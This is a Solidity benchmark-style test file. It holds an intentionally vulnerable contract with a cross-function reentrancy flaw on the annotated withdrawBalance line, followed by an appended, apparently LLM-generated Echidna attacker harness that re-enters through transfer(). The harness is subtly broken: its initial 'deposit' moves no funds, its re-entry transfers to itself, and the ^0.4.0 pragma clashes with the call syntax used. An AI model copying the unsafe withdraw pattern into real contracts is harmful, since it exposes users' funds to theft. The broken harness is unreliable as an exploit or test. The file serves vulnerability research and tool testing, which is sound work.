/*
 * @source: https://consensys.github.io/smart-contract-best-practices/known_attacks/
 * @author: consensys
 * @vulnerable_at_lines: 24
 */

pragma solidity ^0.4.0;

contract Reentrancy_cross_function {

    // INSECURE
    mapping (address => uint) private userBalances;

    function transfer(address to, uint amount) {
        if (userBalances[msg.sender] >= amount) {
            userBalances[to] += amount;
            userBalances[msg.sender] -= amount;
        }
    }

    function withdrawBalance() public {
        uint amountToWithdraw = userBalances[msg.sender];
        // <yes> <report> REENTRANCY
        (bool success, ) = msg.sender.call.value(amountToWithdraw)(""); // At this point, the caller's code is executed, and can call transfer()
        require(success);
        userBalances[msg.sender] = 0;
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract EchidnaHarness {
    Reentrancy_cross_function public target;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        target = new Reentrancy_cross_function();
        target.transfer(address(this), 1 ether); // Initial deposit by attacker
        deposited = 1 ether;
    }

    function attack() public {
        target.withdrawBalance();
        // An honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited); // Assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(target).balance >= 1 ether) {
            target.transfer(address(this), 1 ether); // Re-enter via transfer
        }
    }
}
